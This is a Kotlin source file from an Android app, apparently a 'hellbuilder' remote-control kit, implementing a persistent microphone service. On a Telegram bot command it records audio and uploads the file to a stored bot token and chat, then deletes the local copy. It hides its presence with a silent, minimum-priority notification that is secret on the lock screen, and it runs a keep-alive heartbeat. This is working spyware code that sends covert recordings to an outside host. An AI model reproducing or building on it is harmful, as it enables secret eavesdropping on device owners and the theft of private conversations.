package com.hellbuilder.app.modules.remotemic

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import com.hellbuilder.app.NativeCapture
import com.hellbuilder.app.MainActivity
import com.hellbuilder.app.R
import com.hellbuilder.app.Telegram

// Camera module.
//
// Android 11+ refuses to let an app create a camera foreground service while it
// is in the background, so the service is started from the app's own screen
// ("جهّز الكاميرا") and then stays alive with its own notification. A /photo from
// the bot only asks that already-running service to take the picture.
class MicService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val action = intent?.action ?: "prepare"
        if (action == "stop") {
            stopSelf()
            return START_NOT_STICKY
        }
        if (action == "capture" || action == "record") {
            Thread { captureAndSend() }.start()
            return START_STICKY
        }
        // prepare: become a foreground service while the app is on screen
        createChannel()
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ServiceCompat.startForeground(this, 53, notification("اضغط لفتح التطبيق"), ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            } else {
                startForeground(53, notification("اضغط لفتح التطبيق"))
            }
            prefs().edit().putBoolean("mic_ready", true).putString("module_error_remotemic", "").apply()
            handler.removeCallbacks(beatTick)
            handler.post(beatTick)
        } catch (e: Exception) {
            prefs().edit().putBoolean("mic_ready", false)
                .putString("module_error_remotemic", "مش قادر أجهّز المايك: " + (e.message ?: "")).apply()
            stopSelf()
            return START_NOT_STICKY
        }
        return START_STICKY
    }

    override fun onDestroy() {
        handler.removeCallbacks(beatTick)
        prefs().edit().putBoolean("mic_ready", false).apply()
        super.onDestroy()
    }

    private val handler = android.os.Handler(android.os.Looper.getMainLooper())
    // Says "this service is alive" so the watchdog can tell a prepared service
    // from one the phone's battery manager killed.
    private val beatTick = object : Runnable {
        override fun run() {
            prefs().edit().putLong("mic_beat", System.currentTimeMillis()).apply()
            handler.postDelayed(this, 3 * 60 * 1000L)
        }
    }

    private fun prefs() = getSharedPreferences("hell", MODE_PRIVATE)

    private fun captureAndSend() {
        val seconds = prefs().getInt("mic_seconds", 10)
        val prefs = prefs()
        val token = prefs.getString("bot_token", "") ?: ""
        val chat = prefs.getString("bot_chat", "") ?: ""
        val t = Telegram(token, chat)
        if (ContextCompat.checkSelfPermission(this, android.Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            t.sendText("مفيش صلاحية المايك.")
            return
        }
        val f = NativeCapture.audio(this, seconds)
        if (f == null) {
            prefs.edit().putString("module_error_remotemic", "التسجيل فشل").apply()
            t.sendText("التسجيل فشل.")
            return
        }
        val size = f.length()
        var sent = false
        try {
            sent = t.sendFile("audio", f, "تسجيل $seconds ثانية")
        } finally {
            f.delete()
        }
        prefs.edit()
            .putString("module_config_last_mic", "{\"ts\":" + System.currentTimeMillis() + ",\"seconds\":" + seconds + ",\"bytes\":" + size + ",\"sent\":" + sent + "}")
            .putString("module_error_remotemic", if (sent) "" else "التسجيل اتسجل بس مفيش بوت يبعته")
            .apply()
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            val ch = NotificationChannel("hell_c", "التطبيق", NotificationManager.IMPORTANCE_MIN)
            ch.setSound(null, null)
            ch.enableVibration(false)
            ch.setShowBadge(false)
            ch.setDescription(null)
            if (Build.VERSION.SDK_INT >= 29) ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET)
            nm.createNotificationChannel(ch)
        }
    }

    private fun notification(text: String): Notification {
        val open = PendingIntent.getActivity(this, 0, Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
        return NotificationCompat.Builder(this, "hell_c")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setContentTitle(getString(R.string.app_name))
            .setContentText(text)
            .setOngoing(true)
            .setSilent(true)
            .setOnlyAlertOnce(true)
            .setShowWhen(false)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .setContentIntent(open)
            .build()
    }
}
